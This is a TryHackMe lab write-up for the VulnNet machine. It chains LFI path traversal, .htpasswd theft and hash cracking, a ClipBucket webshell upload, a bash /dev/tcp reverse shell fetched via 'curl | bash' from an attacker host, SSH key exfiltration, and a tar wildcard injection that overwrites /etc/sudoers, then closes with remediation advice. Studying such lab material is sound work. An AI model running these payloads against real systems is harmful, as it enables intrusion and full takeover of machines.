# VulnNet — TryHackMe

**Author:** Deivid_Blazk
**Platform:** TryHackMe
**OS:** Linux
**Difficulty:** Medium

**Attack chain:** Local File Inclusion (LFI) → Virtual host discovery → Apache `.htpasswd` disclosure & hash cracking → ClipBucket v4.0 arbitrary file upload (RCE) → Reverse shell → SSH private key recovery from backups → `tar` wildcard injection (cron) → Root.

---

## 1. Reconnaissance

### Host discovery

A simple ICMP echo request confirms the host is alive and gives a first hint about the operating system.

![ping](images/2026-12-16_16-55.png)

The reply shows `ttl=63` (rounded up to 64), which is characteristic of a **Linux** target.

### Port scanning

Full TCP port sweep to discover every open service:

```bash
nmap -p- --open -sS --min-rate 5000 -n -Pn -vvv <IP> -oG allPorts
```

![nmap port scan](images/2026-12-16_16-56.png)

Service and version detection on the discovered ports:

```bash
nmap -p22,80 -sCV <IP> -oN targeted
```

![nmap service scan](images/2026-12-16_16-57.png)

| Port | Service | Version |
|------|---------|---------|
| 22/tcp | SSH | OpenSSH 7.6p1 (Ubuntu) |
| 80/tcp | HTTP | Apache httpd 2.4.29 (Ubuntu) |

The HTTP title reveals the application name: **VulnNet**. Add the hostname to `/etc/hosts`:

```bash
echo "<IP> vulnnet.thm" | sudo tee -a /etc/hosts
```

---

## 2. Web Enumeration

Browsing to `http://vulnnet.thm` presents the corporate landing page.

![web page](images/2026-12-16_16-58.png)

Reviewing the page source reveals several JavaScript includes worth inspecting.

![source code](images/2026-12-16_16-59.png)

Filtering the source for `.php` references (`Ctrl+F`) exposes an interesting parameter: `index.php?referer=`.

![referer parameter](images/2026-12-16_16-59_1.png)

### Testing the `referer` parameter

Pointing the parameter at `login.php` returns nothing visible.

![login.php test](images/2026-12-16_17-02.png)

However, requesting `login.html` returns the file contents directly in the response (the page is reflected as plain source), confirming the parameter reads files from disk.

![login.html reflected](images/2026-12-16_17-03.png)

### Confirming Local File Inclusion

Supplying a path-traversal payload pointing to `/etc/passwd` succeeds — the server discloses the system's user list.

```
http://vulnnet.thm/index.php?referer=../../../../etc/passwd
```

![LFI /etc/passwd](images/2026-12-16_17-04.png)

> **Finding:** The `referer` parameter is vulnerable to **Local File Inclusion** and allows reading arbitrary files on the host.

---

## 3. Virtual Host Discovery

Fuzzing for virtual hosts uncovers a hidden subdomain:

```bash
ffuf -w /usr/share/wordlists/subdomains.txt -u http://vulnnet.thm \
     -H "Host: FUZZ.vulnnet.thm" -fs <filtered_size>
```

![ffuf vhost discovery](images/2026-12-16_17-06.png)

A new subdomain is found: **`broadcast.vulnnet.thm`**. Add it to `/etc/hosts`:

```bash
echo "<IP> broadcast.vulnnet.thm" | sudo tee -a /etc/hosts
```

Accessing it prompts for HTTP Basic Authentication handled by the server (Apache), not the application.

![broadcast basic auth](images/2026-12-16_17-08.png)

---

## 4. Leveraging LFI to Bypass Basic Auth

Since Basic Auth is enforced by Apache, the credentials live in the server configuration. Reading the default virtual-host config through the LFI reveals where they are stored:

```
http://vulnnet.thm/index.php?referer=../../../../etc/apache2/sites-enabled/000-default.conf
```

![apache config via LFI](images/2026-12-16_17-09.png)

The config references an `AuthUserFile` located at **`/etc/apache2/.htpasswd`**. Reading it through the LFI leaks the username and the hashed password.

```
http://vulnnet.thm/index.php?referer=../../../../etc/apache2/.htpasswd
```

![.htpasswd disclosure](images/2026-12-16_17-10.png)

### Cracking the hash

The recovered Apache hash is cracked offline with John the Ripper:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

![john cracked hash](images/2026-12-16_17-12.png)

With valid credentials, authentication to `broadcast.vulnnet.thm` succeeds.

![authenticated broadcast](images/2026-12-16_17-13.png)

---

## 5. Exploitation — ClipBucket v4.0 (RCE)

The `broadcast` application is running **ClipBucket v4.0**.

![ClipBucket version](images/2026-12-16_17-13_1.png)

A quick `searchsploit` lookup shows this version is affected by multiple flaws, including OS command injection and arbitrary file upload.

```bash
searchsploit clipbucket
```

![searchsploit clipbucket](images/2026-12-16_17-14.png)

A public Python PoC for the **arbitrary file upload** was used:

```
https://github.com/r1nzleer/ClipBucket-Arbitrary-File-Upload.git
```

![github exploit](images/2026-12-16_17-15.png)

The script was adapted with the target URL and an extra header carrying the authenticated **session cookie**, which is required to reach the vulnerable endpoint.

![modified exploit](images/2026-12-16_17-16.png)

On the second attempt the exploit succeeds and uploads a PHP command shell.

![exploit success](images/2026-12-16_17-17.png)

### How the exploit works

The PoC abuses the upload endpoint `/actions/beats_uploader.php` to upload a PHP webshell. The uploaded file can then be executed via:

```
/actions/CB_BEATS_UPLOAD_DIR/<FILE_ID>.php?cmd=<command>
```

![webshell endpoint](images/2026-12-16_17-19.png)

---

## 6. Gaining a Reverse Shell

A Bash reverse-shell one-liner is saved locally as `shell.sh`:

```bash
bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1
```

The attacker serves the payload over HTTP and opens a listener:

```bash
python3 -m http.server 80
nc -nvlp 4444
```

![http server + listener](images/2026-12-16_17-21.png)
![listener ready](images/2026-12-16_17-20.png)

The uploaded webshell is instructed to pull and pipe the payload into Bash:

```bash
curl http://<ATTACKER_IP>/shell.sh | bash
```

![trigger payload](images/2026-12-16_17-22.png)

A reverse shell as the web service account lands on the listener.

![reverse shell](images/2026-12-16_17-23.png)

---

## 7. Lateral Movement — SSH Key from Backups

Searching the filesystem for backup files reveals a `backups` directory under `/var/`:

```bash
find / -name '*.bak' 2>/dev/null
```

![find backups](images/2026-12-16_17-24.png)

Inside `/var/backups` several files are present, the most interesting being a compressed **SSH key backup**.

![ssh key backup](images/2026-12-16_17-25.png)

The archive is exfiltrated by hosting it from the victim and downloading it on the attacker box:

```bash
# On the victim
python3 -m http.server 8080

# On the attacker
wget http://<VICTIM_IP>:8080/ssh-backup.tar.gz
```

![wget archive](images/2026-12-16_17-27.png)

Extracting the archive yields an `id_rsa` private key:

```bash
tar -xzvf ssh-backup.tar.gz
```

![extract id_rsa](images/2026-12-16_17-27_1.png)

### Cracking the key passphrase

The key is passphrase-protected. Convert it to a John-compatible hash and crack it:

```bash
ssh2john id_rsa > id_rsa.hash
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
```

![crack passphrase](images/2026-12-16_17-29.png)

With the passphrase recovered, authenticate over SSH as **`server-management`**:

```bash
ssh -i id_rsa server-management@<VICTIM_IP>
```

![ssh login](images/2026-12-16_17-30.png)

---

## 8. Privilege Escalation — `tar` Wildcard Injection

Enumerating scheduled tasks shows a root cron job running **`/var/opt/backupsrv.sh`** every two minutes.

![crontab](images/2026-12-16_17-31.png)

Inspecting the script, it changes into the `server-management` Documents directory and runs `tar` with a wildcard (`*`) to create backups — as **root**.

![backup script](images/2026-12-16_17-33.png)

Because `tar` treats specially named files in the working directory as command-line options, this is exploitable via **`--checkpoint`** / **`--checkpoint-action`** wildcard injection. Dropping the right filenames makes `tar` execute an arbitrary script as root.

The payload grants our user passwordless `sudo`:

```bash
echo 'echo "server-management ALL=(root) NOPASSWD: ALL" > /etc/sudoers' > exploit.sh
echo "" > "--checkpoint-action=exec=sh exploit.sh"
echo "" > --checkpoint=1
```

After the cron job fires (within two minutes), escalate to root:

```bash
sudo su
```

![root](images/2026-12-16_17-36.png)

> **Root access obtained.**

---

## 9. Remediation

| # | Vulnerability | Recommendation |
|---|---------------|----------------|
| 1 | **Local File Inclusion** (`referer` parameter) | Never pass user input to file-handling functions. Use an allow-list of valid pages, canonicalize paths, and disable path traversal (`basename`, `realpath` checks). |
| 2 | **Credential disclosure via LFI** | Store `.htpasswd` and server configs outside the web root and restrict read access; LFI should never be able to reach them in the first place. |
| 3 | **Weak Basic Auth password** | Enforce strong, unique passwords resistant to offline dictionary attacks; rotate any credential that may have been exposed. |
| 4 | **Outdated ClipBucket v4.0 (RCE)** | Upgrade to a supported, patched version; validate and restrict file uploads (type, extension, execution permissions on upload directories). |
| 5 | **SSH private key left in backups** | Do not store private keys in web-reachable or world-readable locations; use strong passphrases and rotate exposed keys. |
| 6 | **`tar` wildcard injection in root cron** | Avoid wildcards with privileged `tar`; use absolute paths (`./` prefix or `--` to stop option parsing), and never run backup scripts over user-writable directories as root. |

---

*Writeup by **Deivid_Blazk** — part of the [Labs-Writeups](https://github.com/Kevon99/Labs-Writeups) collection.*
